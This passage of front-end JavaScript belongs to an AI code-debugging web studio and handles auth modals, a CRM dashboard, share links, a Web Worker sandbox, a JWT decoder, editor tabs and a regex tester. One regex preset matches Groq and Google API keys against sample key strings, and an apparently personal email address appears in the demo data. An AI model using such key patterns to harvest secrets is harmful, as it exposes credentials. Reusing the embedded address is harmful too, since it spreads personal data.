      const data = await res.json();

      if (res.status === 429 && data.error?.upgradeAction === 'SIGN_IN_WITH_KARYA_SAARTHI') {
        state.remainingFree = 0;
        updateAuthUI();
        els.quotaAlert.classList.remove('is-hidden');
        els.emptyResult.classList.remove('is-hidden');
        openAuthModal('signup');
        return null;
      }

      if (!res.ok) {
        els.apiErrorBanner.textContent = data.error?.message || 'Unable to analyze code right now.';
        els.apiErrorBanner.classList.remove('is-hidden');
        els.emptyResult.classList.remove('is-hidden');
        return null;
      }

      if (typeof data.meta?.remainingFreeRequests === 'number') {
        state.remainingFree = data.meta.remainingFreeRequests;
        updateAuthUI();
      }

      displayAnalysisResult(data, currentCode);
      state.history.unshift({
        language: payload.language || 'javascript',
        mode: payload.mode || 'debug',
        originalCode: currentCode,
        data,
      });
      state.history = state.history.slice(0, 6);
      renderHistory();
      return data;
    } catch {
      els.apiErrorBanner.textContent = 'Network error reaching Saarthi CodePilot API on localhost.';
      els.apiErrorBanner.classList.remove('is-hidden');
      els.emptyResult.classList.remove('is-hidden');
      return null;
    } finally {
      els.loadingSkeleton.classList.add('is-hidden');
      els.analyzeBtn.disabled = false;
    }
  }

  function openAuthModal(tabName = 'signup') {
    els.authBackdrop.classList.remove('is-hidden');
    els.signupError.classList.add('is-hidden');
    els.loginError.classList.add('is-hidden');
    els.welcomeCard.classList.add('is-hidden');
    switchAuthTab(tabName);
    const firstInput =
      tabName === 'signup'
        ? document.getElementById('signup-name')
        : document.getElementById('login-email');
    if (firstInput) firstInput.focus();
  }

  function closeAuthModal() {
    els.authBackdrop.classList.add('is-hidden');
  }

  function switchAuthTab(tabName) {
    els.modalTabs.forEach((btn) => {
      const active = btn.dataset.authTab === tabName;
      btn.classList.toggle('is-active', active);
      btn.setAttribute('aria-selected', String(active));
    });
    els.signupForm.classList.toggle('is-hidden', tabName !== 'signup');
    els.loginForm.classList.toggle('is-hidden', tabName !== 'login');
  }

  async function handleSignupSubmit(event) {
    event.preventDefault();
    els.signupError.classList.add('is-hidden');

    const formData = new FormData(els.signupForm);
    const body = {
      name: String(formData.get('name') || '').trim(),
      email: String(formData.get('email') || '').trim(),
      phone: String(formData.get('phone') || '').trim(),
      platform: 'web',
    };
    const pwd = String(formData.get('password') || '');
    if (pwd) body.password = pwd;

    try {
      const res = await fetch('/api/webhooks/extension-signup', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Idempotency-Key': `studio-${body.email.toLowerCase()}`,
        },
        body: JSON.stringify(body),
      });
      const data = await res.json();
      if (!res.ok) {
        els.signupError.textContent = data.error?.message || 'Sign up failed.';
        els.signupError.classList.remove('is-hidden');
        return;
      }

      state.token = data.token;
      state.user = data.user;
      localStorage.setItem('saarthi_jwt', state.token);
      localStorage.setItem('saarthi_user', JSON.stringify(state.user));
      updateAuthUI();

      els.welcomeText.textContent = `Lead synced (${data.lead.source} · ${data.lead.interest}). Welcome email: "${data.lead.welcomeEmailMessage}"`;
      els.welcomeCard.classList.remove('is-hidden');
      showToast('Signed in with Karya Saarthi — unlimited AI fixes unlocked!');
      void loadDashboardOverview();
    } catch {
      els.signupError.textContent = 'Could not connect to Karya Saarthi CRM webhook.';
      els.signupError.classList.remove('is-hidden');
    }
  }

  async function handleLoginSubmit(event) {
    event.preventDefault();
    els.loginError.classList.add('is-hidden');
    const formData = new FormData(els.loginForm);
    try {
      const res = await fetch('/api/auth/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          email: String(formData.get('email') || '').trim(),
          password: String(formData.get('password') || ''),
        }),
      });
      const data = await res.json();
      if (!res.ok) {
        els.loginError.textContent = data.error?.message || 'Invalid credentials.';
        els.loginError.classList.remove('is-hidden');
        return;
      }

      state.token = data.token;
      state.user = data.user;
      localStorage.setItem('saarthi_jwt', state.token);
      localStorage.setItem('saarthi_user', JSON.stringify(state.user));
      updateAuthUI();
      closeAuthModal();
      showToast(`Welcome back, ${data.user.name}!`);
    } catch {
      els.loginError.textContent = 'Network error during login.';
      els.loginError.classList.remove('is-hidden');
    }
  }

  async function loadDashboardOverview() {
    try {
      const res = await fetch('/api/dashboard/overview');
      if (!res.ok) return;
      const data = await res.json();

      els.statStorage.textContent = data.storage.activeProvider.toUpperCase();
      els.statProject.textContent = data.storage.emulatorHost
        ? `Firestore Emulator (${data.storage.emulatorHost})`
        : `Firebase Project: ${data.storage.firebaseProjectId}`;
      els.statUsers.textContent = String(data.stats.totalUsers);
      els.statAnalyses.textContent = String(data.stats.totalAnalyses);
      els.statLatency.textContent = `Avg latency: ${data.stats.avgLatencyMs} ms`;
      els.statLeads.textContent = `${data.stats.syncedCRMLeads} / ${data.stats.totalCRMLeads}`;

      els.crmLeadsTbody.replaceChildren();
      if (!data.recentLeads.length) {
        const tr = document.createElement('tr');
        const td = document.createElement('td');
        td.colSpan = 5;
        td.className = 'empty-cell';
        td.textContent = 'No extension leads synced yet. Sign up via the modal to trigger a live CRM sync.';
        tr.appendChild(td);
        els.crmLeadsTbody.appendChild(tr);
      } else {
        data.recentLeads.forEach((lead) => {
          const tr = document.createElement('tr');

          const tdName = document.createElement('td');
          const strong = document.createElement('strong');
          strong.textContent = lead.name;
          tdName.appendChild(strong);

          const tdContact = document.createElement('td');
          tdContact.className = 'mono';
          tdContact.textContent = `${lead.email} · ${lead.phone}`;

          const tdSource = document.createElement('td');
          tdSource.textContent = `${lead.source} (${lead.interest})`;

          const tdSync = document.createElement('td');
          const syncBadge = document.createElement('span');
          syncBadge.className = `badge ${lead.crmSyncStatus === 'synced' ? 'badge-ok' : 'badge-warn'}`;
          syncBadge.textContent = lead.crmSyncStatus === 'synced' ? '● Synced' : lead.crmSyncStatus;
          tdSync.appendChild(syncBadge);

          const tdEmail = document.createElement('td');
          const emailBadge = document.createElement('span');
          emailBadge.className = `badge ${lead.welcomeEmailTriggered ? 'badge-ok' : 'badge-warn'}`;
          emailBadge.textContent = lead.welcomeEmailTriggered ? '✓ Triggered' : 'Pending';
          tdEmail.appendChild(emailBadge);

          tr.append(tdName, tdContact, tdSource, tdSync, tdEmail);
          els.crmLeadsTbody.appendChild(tr);
        });
      }

      els.codeLogsTbody.replaceChildren();
      if (!data.recentLogs.length) {
        const tr = document.createElement('tr');
        const td = document.createElement('td');
        td.colSpan = 5;
        td.className = 'empty-cell';
        td.textContent = 'Run Explain & Fix in IDE Studio to record live analysis logs.';
        tr.appendChild(td);
        els.codeLogsTbody.appendChild(tr);
      } else {
        data.recentLogs.forEach((log) => {
          const tr = document.createElement('tr');

          const tdLang = document.createElement('td');
          const langBadge = document.createElement('span');
          langBadge.className = 'badge badge-lang';
          langBadge.textContent = `${log.language} · ${log.mode}`;
          tdLang.appendChild(langBadge);

          const tdErr = document.createElement('td');
          const errBadge = document.createElement('span');
          errBadge.className = `badge ${log.mode === 'optimize' ? 'badge-warn' : 'badge-err'}`;
          errBadge.textContent = log.errorType;
          tdErr.appendChild(errBadge);

          const tdProv = document.createElement('td');
          tdProv.textContent = log.fallbackUsed ? `${log.aiProvider} (fallback)` : log.aiProvider;

          const tdLat = document.createElement('td');
          const latBadge = document.createElement('span');
          latBadge.className = 'badge badge-ok';
          latBadge.textContent = `${log.latencyMs} ms`;
          tdLat.appendChild(latBadge);

          const tdSnip = document.createElement('td');
          tdSnip.className = 'snippet-cell';
          tdSnip.textContent = log.codeSnippet.replace(/\s+/g, ' ');

          tr.append(tdLang, tdErr, tdProv, tdLat, tdSnip);
          els.codeLogsTbody.appendChild(tr);
        });
      }

      if (els.sentryStatusPill && data.monitoring) {
        els.sentryStatusPill.textContent = data.monitoring.sentryConfigured
          ? 'Sentry Active'
          : 'Sentry Ready (Set SENTRY_DSN)';
      }
      if (els.feedbackTbody) {
        els.feedbackTbody.replaceChildren();
        const items = data.recentFeedback || [];
        if (!items.length) {
          const tr = document.createElement('tr');
          const td = document.createElement('td');
          td.colSpan = 4;
          td.className = 'empty-cell';
          td.textContent = 'No feedback submitted yet. Use the Feedback button in the top bar.';
          tr.appendChild(td);
          els.feedbackTbody.appendChild(tr);
        } else {
          items.forEach((fb) => {
            const tr = document.createElement('tr');
            [`${fb.rating}/5`, fb.category, fb.platform, fb.message].forEach((val) => {
              const td = document.createElement('td');
              td.textContent = val;
              tr.appendChild(td);
            });
            els.feedbackTbody.appendChild(tr);
          });
        }
      }
    } catch {
      // Quietly ignore transient offline refresh
    }
  }

  // Event bindings
  els.navTabs.forEach((tab) => {
    tab.addEventListener('click', () => switchView(tab.dataset.view));
  });

  if (els.appearanceBtn && els.appearancePopover) {
    els.appearanceBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      const isHidden = els.appearancePopover.classList.contains('is-hidden');
      setAppearanceOpen(isHidden);
    });
    document.addEventListener('click', (e) => {
      if (
        !els.appearancePopover.classList.contains('is-hidden') &&
        !els.appearancePopover.contains(e.target) &&
        !els.appearanceBtn.contains(e.target)
      ) {
        setAppearanceOpen(false);
      }
    });
  }

  els.themeBtns.forEach((btn) => {
    btn.addEventListener('click', () => applyTheme(btn.dataset.themeChoice, true));
  });

  els.bgBtns.forEach((btn) => {
    btn.addEventListener('click', () => applyBackground(btn.dataset.bgChoice, true));
  });

  els.surfaceBtns.forEach((btn) => {
    btn.addEventListener('click', () => applySurface(btn.dataset.surfaceChoice, true));
  });

  els.fontSizeBtns.forEach((btn) => {
    btn.addEventListener('click', () => applyFontSize(btn.dataset.fontSize, true));
  });

  if (els.nextSampleBtn) {
    els.nextSampleBtn.addEventListener('click', () => {
      const idx = PRESET_KEYS.indexOf(els.presetSelect.value);
      const nextKey = PRESET_KEYS[(idx + 1) % PRESET_KEYS.length];
      loadPreset(nextKey);
      showToast(`Loaded sample: ${PRESET_FILENAMES[nextKey]}`);
    });
  }

  els.codeInput.addEventListener('scroll', () => {
    if (els.codeHighlight) {
      els.codeHighlight.scrollTop = els.codeInput.scrollTop;
      els.codeHighlight.scrollLeft = els.codeInput.scrollLeft;
    }
    els.lineGutter.scrollTop = els.codeInput.scrollTop;
  });

  els.presetSelect.addEventListener('change', (e) => loadPreset(e.target.value));
  els.modeBtns.forEach((btn) => {
    btn.addEventListener('click', () => setMode(btn.dataset.mode));
  });
  els.outputViewBtns.forEach((btn) => {
    btn.addEventListener('click', () => setOutputView(btn.dataset.outputView));
  });

  els.codeInput.addEventListener('input', renderRealtimeDiagnostics);

  els.formatCodeBtn.addEventListener('click', () => {
    els.codeInput.value = els.codeInput.value
      .split('\n')
      .map((l) => l.replace(/\s+$/, ''))
      .join('\n')
      .trim();
    renderRealtimeDiagnostics();
    showToast('Cleaned trailing whitespace & formatted editor');
  });

  els.resetPresetBtn.addEventListener('click', () => {
    loadPreset(els.presetSelect.value);
    showToast('Reset editor to preset');
  });

  els.downloadCodeBtn.addEventListener('click', () => {
    const ext = getFileExtension(els.languageSelect.value);
    downloadTextFile(`saarthi-snippet.${ext}`, els.codeInput.value);
    showToast(`Downloaded saarthi-snippet.${ext}`);
  });

  function encodeSharePayload(payload) {
    const json = JSON.stringify(payload);
    const bytes = new TextEncoder().encode(json);
    let binary = '';
    bytes.forEach((b) => { binary += String.fromCharCode(b); });
    return btoa(binary).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }

  function decodeSharePayload(encoded) {
    const pad = encoded.length % 4 === 0 ? '' : '='.repeat(4 - (encoded.length % 4));
    const b64 = encoded.replace(/-/g, '+').replace(/_/g, '/') + pad;
    const binary = atob(b64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
    return JSON.parse(new TextDecoder().decode(bytes));
  }

  async function shareCurrentSnippet() {
    try {
      const encoded = encodeSharePayload({
        l: els.languageSelect.value,
        m: state.mode,
        c: els.codeInput.value,
        e: els.errorInput.value,
      });
      const shareUrl = `${window.location.origin}${window.location.pathname}#s=${encoded}`;
      window.history.replaceState(null, '', `#s=${encoded}`);
      await navigator.clipboard.writeText(shareUrl);
      showToast('Shareable snippet link copied to clipboard');
    } catch {
      showToast('Updated URL with shareable snippet');
    }
  }

  function tryLoadSharedSnippetFromHash() {
    const hash = window.location.hash || '';
    if (!hash.startsWith('#s=')) return false;
    try {
      const data = decodeSharePayload(hash.slice(3));
      if (!data || typeof data.c !== 'string') return false;
      if (data.l && els.languageSelect.querySelector(`option[value="${data.l}"]`)) {
        els.languageSelect.value = data.l;
      }
      if (data.m && ['debug', 'optimize', 'diagnostics'].includes(data.m)) {
        setMode(data.m);
      }
      els.codeInput.value = data.c;
      els.errorInput.value = typeof data.e === 'string' ? data.e : '';
      if (els.editorFilename) {
        els.editorFilename.textContent = `shared.${getFileExtension(els.languageSelect.value)}`;
      }
      renderRealtimeDiagnostics();
      showToast('Loaded shared code snippet from link');
      return true;
    } catch {
      return false;
    }
  }

  if (els.shareSnippetBtn) {
    els.shareSnippetBtn.addEventListener('click', () => void shareCurrentSnippet());
  }

  // Toggle detailed code quality metrics drawer
  if (els.healthScoreBadge && els.metricsDrawer) {
    els.healthScoreBadge.addEventListener('click', () => {
      const hidden = els.metricsDrawer.classList.toggle('is-hidden');
      els.healthScoreBadge.setAttribute('aria-expanded', String(!hidden));
    });
  }

  // Open local code file & Drag-and-Drop onto editor
  function detectLanguageFromFilename(filename) {
    const lower = String(filename || '').toLowerCase();
    if (lower.endsWith('.ts') || lower.endsWith('.tsx')) return 'typescript';
    if (lower.endsWith('.py')) return 'python';
    if (lower.endsWith('.cpp') || lower.endsWith('.cc') || lower.endsWith('.h')) return 'cpp';
    if (lower.endsWith('.java')) return 'java';
    return 'javascript';
  }

  function loadLocalCodeFile(file) {
    if (!file) return;
    if (file.size > 200 * 1024) {
      showToast('File too large (max 200 KB)');
      return;
    }
    const reader = new FileReader();
    reader.onload = () => {
      createNewTab({
        name: file.name,
        language: detectLanguageFromFilename(file.name),
        code: String(reader.result || ''),
        error: '',
        mode: state.mode,
      });
      showToast(`Opened ${file.name} in new tab`);
    };
    reader.readAsText(file);
  }

  if (els.openFileBtn && els.fileUploadInput) {
    els.openFileBtn.addEventListener('click', () => els.fileUploadInput.click());
    els.fileUploadInput.addEventListener('change', (e) => {
      const file = e.target.files?.[0];
      if (file) loadLocalCodeFile(file);
      els.fileUploadInput.value = '';
    });
  }

  if (els.editorShell) {
    els.editorShell.addEventListener('dragover', (e) => {
      e.preventDefault();
      els.editorShell.classList.add('is-dragover');
    });
    els.editorShell.addEventListener('dragleave', () => {
      els.editorShell.classList.remove('is-dragover');
    });
    els.editorShell.addEventListener('drop', (e) => {
      e.preventDefault();
      els.editorShell.classList.remove('is-dragover');
      const file = e.dataTransfer?.files?.[0];
      if (file) loadLocalCodeFile(file);
    });
  }

  // Isolated JS Sandbox Runner (Web Worker with 1500ms timeout)
  let activeSandboxWorker = null;
  function appendConsoleLine(text, variant = '') {
    if (!els.consoleOutput) return;
    const div = document.createElement('div');
    div.className = `console-line${variant ? ' ' + variant : ''}`;
    div.textContent = text;
    els.consoleOutput.appendChild(div);
  }

  function runJsSandbox() {
    if (!els.consoleDrawer || !els.consoleOutput) return;
    const lang = els.languageSelect.value;
    els.consoleDrawer.classList.remove('is-hidden');
    els.consoleOutput.replaceChildren();

    if (lang !== 'javascript') {
      if (els.consoleMeta) els.consoleMeta.textContent = `Sandbox supports JS · Use Explain & Fix for ${lang}`;
      appendConsoleLine(`Browser sandbox executes JavaScript directly. Click "Explain & Fix" for AI debugging of ${lang}.`, 'is-muted');
      return;
    }

    if (activeSandboxWorker) {
      activeSandboxWorker.terminate();
      activeSandboxWorker = null;
    }

    if (els.consoleMeta) els.consoleMeta.textContent = 'Running in isolated worker…';
    const worker = new Worker('/sandbox-worker.js');
    activeSandboxWorker = worker;

    const killTimer = setTimeout(() => {
      worker.terminate();
      activeSandboxWorker = null;
      if (els.consoleMeta) els.consoleMeta.textContent = 'Timed out (1500 ms)';
      appendConsoleLine('Execution terminated: exceeded 1500ms safety timeout (possible infinite loop).', 'is-error');
      els.errorInput.value = 'TimeoutError: Possible infinite loop (>1500ms)';
    }, 1500);

    worker.onmessage = (event) => {
      clearTimeout(killTimer);
      worker.terminate();
      activeSandboxWorker = null;
      const { ok, logs = [], error, durationMs } = event.data || {};
      if (els.consoleMeta) {
        els.consoleMeta.textContent = ok ? `Completed in ${durationMs} ms` : `Runtime Error · ${durationMs} ms`;
      }
      logs.forEach((entry) => {
        appendConsoleLine(entry.text, entry.level === 'warn' ? 'is-warn' : entry.level === 'error' ? 'is-error' : '');
      });
      if (!ok && error) {
        appendConsoleLine(`✖ ${error}`, 'is-error');
        els.errorInput.value = error;
        showToast('Runtime error captured into Terminal Error input');
      } else if (logs.length === 0) {
        appendConsoleLine('(Executed cleanly with no console output)', 'is-muted');
      }
    };

    worker.onerror = (err) => {
      clearTimeout(killTimer);
      worker.terminate();
      activeSandboxWorker = null;
      if (els.consoleMeta) els.consoleMeta.textContent = 'Worker error';
      appendConsoleLine(`✖ ${err.message || 'Sandbox execution error'}`, 'is-error');
    };

    worker.postMessage({ code: els.codeInput.value });
  }

  if (els.runSandboxBtn) els.runSandboxBtn.addEventListener('click', runJsSandbox);
  if (els.clearConsoleBtn) {
    els.clearConsoleBtn.addEventListener('click', () => {
      els.consoleOutput?.replaceChildren();
      els.consoleDrawer?.classList.add('is-hidden');
    });
  }

  // Offline JWT Token Decoder & Inspector
  function decodeBase64UrlJson(part) {
    const pad = part.length % 4 === 0 ? '' : '='.repeat(4 - (part.length % 4));
    const b64 = part.replace(/-/g, '+').replace(/_/g, '/') + pad;
    const binary = atob(b64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
    return JSON.parse(new TextDecoder().decode(bytes));
  }

  function decodeJwtInput() {
    if (!els.jwtInput || !els.jwtHeaderOut || !els.jwtPayloadOut || !els.jwtStatusPill) return;
    const raw = els.jwtInput.value.trim().replace(/^Bearer\s+/i, '');
    if (!raw) {
      els.jwtHeaderOut.textContent = '{}';
      els.jwtPayloadOut.textContent = '{}';
      els.jwtStatusPill.textContent = 'Paste a JWT';
      return;
    }
    const parts = raw.split('.');
    if (parts.length < 2) {
      els.jwtStatusPill.textContent = 'Invalid JWT format';
      els.jwtHeaderOut.textContent = 'Expected header.payload.signature';
      els.jwtPayloadOut.textContent = '{}';
      return;
    }
    try {
      const header = decodeBase64UrlJson(parts[0]);
      const payload = decodeBase64UrlJson(parts[1]);
      els.jwtHeaderOut.textContent = JSON.stringify(header, null, 2);
      els.jwtPayloadOut.textContent = JSON.stringify(payload, null, 2);
      if (typeof payload.exp === 'number') {
        const diffSec = payload.exp - Math.floor(Date.now() / 1000);
        if (diffSec <= 0) {
          els.jwtStatusPill.textContent = 'Expired JWT';
        } else {
          const hrs = Math.floor(diffSec / 3600);
          els.jwtStatusPill.textContent = hrs >= 24 ? `Valid · ${Math.floor(hrs / 24)}d left` : `Valid · ${hrs}h left`;
        }
      } else {
        els.jwtStatusPill.textContent = `Decoded (${header.alg || 'JWT'})`;
      }
    } catch {
      els.jwtStatusPill.textContent = 'Malformed Base64URL';
      els.jwtHeaderOut.textContent = 'Unable to decode token';
      els.jwtPayloadOut.textContent = '{}';
    }
  }

  if (els.jwtInput) {
    els.jwtInput.addEventListener('input', decodeJwtInput);
  }
  if (els.jwtInspectSessionBtn) {
    els.jwtInspectSessionBtn.addEventListener('click', () => {
      if (!state.token) {
        showToast('Sign in with Karya Saarthi first to inspect your live session JWT');
        return;
      }
      els.jwtInput.value = state.token;
      decodeJwtInput();
      showToast('Loaded your active Saarthi session JWT');
    });
  }
  if (els.jwtSampleBtn) {
    els.jwtSampleBtn.addEventListener('click', () => {
      const h = encodeSharePayload({ alg: 'HS256', typ: 'JWT' });
      const p = encodeSharePayload({
        sub: 'usr_saarthi_demo',
        name: 'Endenko',
        email: 'endergaming134@gmail.com',
        plan: 'pro',
        iss: 'saarthi-codepilot-api',
        iat: Math.floor(Date.now() / 1000),
        exp: Math.floor(Date.now() / 1000) + 7 * 86400,
      });
      els.jwtInput.value = `${h}.${p}.demo_signature_not_verified_offline`;
      decodeJwtInput();
    });
  }
  if (els.jwtClearBtn) {
    els.jwtClearBtn.addEventListener('click', () => {
      els.jwtInput.value = '';
      decodeJwtInput();
    });
  }

  // Multi-File Scratchpad Tabs (auto-saved to localStorage)
  let editorTabs = [];
  let activeTabId = '';
  let tabSeq = 1;

  function persistTabs() {
    try {
      localStorage.setItem('saarthi_tabs', JSON.stringify({ activeTabId, tabs: editorTabs }));
    } catch {
      // Ignore storage quota errors
    }
  }

  function syncActiveTabFromEditor() {
    const tab = editorTabs.find((t) => t.id === activeTabId);
    if (!tab) return;
    tab.code = els.codeInput.value;
    tab.language = els.languageSelect.value;
    tab.error = els.errorInput.value;
    tab.mode = state.mode;
    persistTabs();
  }

  function renderTabs() {
    if (!els.editorTabsStrip) return;
    els.editorTabsStrip.replaceChildren();
    editorTabs.forEach((tab) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = `editor-tab-pill${tab.id === activeTabId ? ' is-active' : ''}`;
      btn.setAttribute('role', 'tab');
      btn.setAttribute('aria-selected', String(tab.id === activeTabId));

      const label = document.createElement('span');
      label.textContent = tab.name;
      btn.appendChild(label);

      if (editorTabs.length > 1) {
        const closeX = document.createElement('span');
        closeX.className = 'tab-close-x';
        closeX.textContent = '×';
        closeX.title = `Close ${tab.name}`;
        closeX.addEventListener('click', (e) => {
          e.stopPropagation();
          closeTab(tab.id);
        });
        btn.appendChild(closeX);
      }

      btn.addEventListener('click', () => switchTab(tab.id));
      els.editorTabsStrip.appendChild(btn);
    });
  }

  function switchTab(id) {
    const target = editorTabs.find((t) => t.id === id);
    if (!target) return;
    if (activeTabId && activeTabId !== id) {
      syncActiveTabFromEditor();
    }
    activeTabId = target.id;
    els.codeInput.value = target.code;
    els.languageSelect.value = target.language;
    els.errorInput.value = target.error || '';
    if (target.mode) setMode(target.mode);
    renderTabs();
    renderRealtimeDiagnostics();
    persistTabs();
  }

  function createNewTab(initial = null) {
    if (editorTabs.length >= 6) {
      showToast('Maximum 6 open tabs reached — close a tab first');
      return;
    }
    syncActiveTabFromEditor();
    const id = `tab-${Date.now()}-${tabSeq++}`;
    const tab = initial
      ? { id, ...initial }
      : {
          id,
          name: `scratch-${editorTabs.length + 1}.js`,
          language: 'javascript',
          mode: 'debug',
          error: '',
          code: '// New scratchpad tab\nfunction greet(name) {\n  return `Hello, ${name}!`;\n}\nconsole.log(greet("Saarthi"));\n',
        };
    editorTabs.push(tab);
    activeTabId = id;
    els.codeInput.value = tab.code;
    els.languageSelect.value = tab.language;
    els.errorInput.value = tab.error;
    setMode(tab.mode || 'debug');
    renderTabs();
    renderRealtimeDiagnostics();
    persistTabs();
  }

  function closeTab(id) {
    if (editorTabs.length <= 1) return;
    const idx = editorTabs.findIndex((t) => t.id === id);
    if (idx === -1) return;
    editorTabs.splice(idx, 1);
    if (activeTabId === id) {
      const next = editorTabs[Math.max(0, idx - 1)];
      activeTabId = '';
      switchTab(next.id);
    } else {
      renderTabs();
      persistTabs();
    }
  }

  function initEditorTabs() {
    try {
      const saved = JSON.parse(localStorage.getItem('saarthi_tabs') || 'null');
      if (saved && Array.isArray(saved.tabs) && saved.tabs.length > 0) {
        editorTabs = saved.tabs.slice(0, 6);
        const match = editorTabs.find((t) => t.id === saved.activeTabId) || editorTabs[0];
        activeTabId = match.id;
        els.codeInput.value = match.code;
        els.languageSelect.value = match.language || 'javascript';
        els.errorInput.value = match.error || '';
        setMode(match.mode || 'debug');
        renderTabs();
        renderRealtimeDiagnostics();
        return;
      }
    } catch {
      // Fall back to default preset tab
    }
    const defaultId = 'tab-default';
    editorTabs = [
      {
        id: defaultId,
        name: PRESET_FILENAMES[els.presetSelect.value] || 'sumOrderTotals.js',
        language: els.languageSelect.value,
        mode: state.mode,
        error: els.errorInput.value,
        code: els.codeInput.value,
      },
    ];
    activeTabId = defaultId;
    renderTabs();
  }

  if (els.addTabBtn) els.addTabBtn.addEventListener('click', () => createNewTab());
  els.codeInput.addEventListener('input', syncActiveTabFromEditor);
  els.errorInput.addEventListener('input', syncActiveTabFromEditor);
  els.languageSelect.addEventListener('change', syncActiveTabFromEditor);
  els.presetSelect.addEventListener('change', () => {
    const tab = editorTabs.find((t) => t.id === activeTabId);
    if (tab) {
      tab.name = PRESET_FILENAMES[els.presetSelect.value] || tab.name;
      syncActiveTabFromEditor();
      renderTabs();
    }
  });

  // Focus Mode (Full-Width Distraction-Free Workbench)
  function toggleFocusMode(forceState) {
    const next = typeof forceState === 'boolean' ? forceState : !document.body.classList.contains('is-focus-mode');
    document.body.classList.toggle('is-focus-mode', next);
    if (els.focusModeBtn) els.focusModeBtn.setAttribute('aria-pressed', String(next));
    localStorage.setItem('saarthi_focus_mode', next ? '1' : '0');
    showToast(next ? 'Focus Mode enabled (full width)' : 'Standard layout restored');
  }
  if (els.focusModeBtn) {
    els.focusModeBtn.addEventListener('click', () => toggleFocusMode());
  }

  // Offline Regex Tester & Live Match Highlighter
  const REGEX_PRESETS = {
    email: {
      pattern: '[\\w.+-]+@[\\w-]+\\.[\\w.-]+',
      flags: 'gi',
      text: 'Contact support@karyasaarthi.com or endergaming134@gmail.com for onboarding.',
    },
    apikey: {
      pattern: '(gsk_[A-Za-z0-9]{12,}|AIza[0-9A-Za-z\\-_]{20,})',
      flags: 'g',
      text: 'GROQ=gsk_demoSecretKey1234567890\nGEMINI=AIzaSyExampleKeyValue12345678901234',
    },
    log: {
      pattern: '\\[(\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}:\\d{2})\\]\\s+(ERROR|WARN)',
      flags: 'g',
      text: '[2026-12-22 10:15:02] ERROR Database timeout\n[2026-12-22 10:15:09] INFO Retried OK\n[2026-12-22 10:16:40] WARN Rate limit 90%',
    },
  };

  function runRegexTester() {
    if (!els.regexPatternInput || !els.regexFlagsInput || !els.regexTestInput || !els.regexPreview || !els.regexStatusPill) return;
    const pattern = els.regexPatternInput.value;
    const rawFlags = els.regexFlagsInput.value.replace(/[^gimsuy]/g, '');
    const text = els.regexTestInput.value;

    els.regexPreview.replaceChildren();
    if (!pattern) {
      els.regexStatusPill.textContent = 'Enter pattern';
      els.regexPreview.textContent = text;
      return;
    }

    try {
      const flags = rawFlags.includes('g') ? rawFlags : `${rawFlags}g`;
      const re = new RegExp(pattern, flags);
      let lastIdx = 0;
      let count = 0;
      let m;
      while ((m = re.exec(text)) !== null) {
        if (m[0].length === 0) {
          re.lastIndex++;
          continue;
        }
        if (m.index > lastIdx) {
          els.regexPreview.appendChild(document.createTextNode(text.slice(lastIdx, m.index)));
        }
        const hit = document.createElement('span');
        hit.className = 'regex-hit';
        hit.textContent = m[0];
        hit.title = m.length > 1 ? `Groups: ${m.slice(1).join(', ')}` : `Match #${count + 1}`;
        els.regexPreview.appendChild(hit);
        lastIdx = m.index + m[0].length;
        count++;
        if (count >= 100) break;
      }
      if (lastIdx < text.length) {
        els.regexPreview.appendChild(document.createTextNode(text.slice(lastIdx)));
      }
      els.regexStatusPill.textContent = `${count} match${count === 1 ? '' : 'es'}`;
    } catch (err) {
      els.regexStatusPill.textContent = 'Invalid Regex';
      els.regexPreview.textContent = err instanceof Error ? err.message : 'Invalid regular expression';
    }
  }

  if (els.regexPatternInput) els.regexPatternInput.addEventListener('input', runRegexTester);
  if (els.regexFlagsInput) els.regexFlagsInput.addEventListener('input', runRegexTester);
  if (els.regexTestInput) els.regexTestInput.addEventListener('input', runRegexTester);
  els.regexPresetBtns.forEach((btn) => {
    btn.addEventListener('click', () => {
      const cfg = REGEX_PRESETS[btn.dataset.regexPreset];
      if (!cfg) return;
      els.regexPatternInput.value = cfg.pattern;
      els.regexFlagsInput.value = cfg.flags;
      els.regexTestInput.value = cfg.text;
      runRegexTester();
    });
  });

  // IDE Tab / Shift+Tab indentation in code editor
  els.codeInput.addEventListener('keydown', (e) => {
    if (e.key !== 'Tab') return;
    e.preventDefault();
    const start = els.codeInput.selectionStart;
    const end = els.codeInput.selectionEnd;
    const val = els.codeInput.value;
    if (e.shiftKey) {
      const lineStart = val.lastIndexOf('\n', start - 1) + 1;
      if (val.slice(lineStart, lineStart + 2) === '  ') {
        els.codeInput.value = val.slice(0, lineStart) + val.slice(lineStart + 2);
        els.codeInput.selectionStart = Math.max(lineStart, start - 2);
        els.codeInput.selectionEnd = Math.max(lineStart, end - 2);
        renderRealtimeDiagnostics();
      }
    } else {
      els.codeInput.value = val.slice(0, start) + '  ' + val.slice(end);
      els.codeInput.selectionStart = els.codeInput.selectionEnd = start + 2;
      renderRealtimeDiagnostics();
    }
  });

  if (els.exportReportBtn) {
    els.exportReportBtn.addEventListener('click', () => {
      if (!state.lastFixedCode) return;
      const lang = els.languageSelect.value;
      const md = [
        '# Saarthi CodePilot — AI Debug Report',
        '',
        `- **Language:** \`${lang}\``,
        `- **Mode:** \`${state.mode}\``,
        `- **Error Type:** \`${els.metaErrorType?.textContent || 'LogicError'}\``,
        `- **Telemetry:** ${els.telemetryProvider?.textContent || ''} · ${els.telemetryLatency?.textContent || ''}`,
        '',
        '## Root Cause Explanation',
        els.resultExplanation?.textContent || '',
        '',
        '## Original Code',
        '```' + lang,
        state.lastOriginalCode || '',
        '```',
        '',
        '## Fixed Code',
        '```' + lang,
        state.lastFixedCode || '',
        '```',
        '',
        '## Best Practice',
        els.resultBestPractice?.textContent || '',
        '',
      ].join('\n');
      downloadTextFile('saarthi-debug-report.md', md);
      showToast('Exported saarthi-debug-report.md');
    });
  }

  els.downloadFixedBtn.addEventListener('click', () => {
    if (!state.lastFixedCode) return;
    const ext = getFileExtension(els.languageSelect.value);
    downloadTextFile(`saarthi-fixed.${ext}`, state.lastFixedCode);
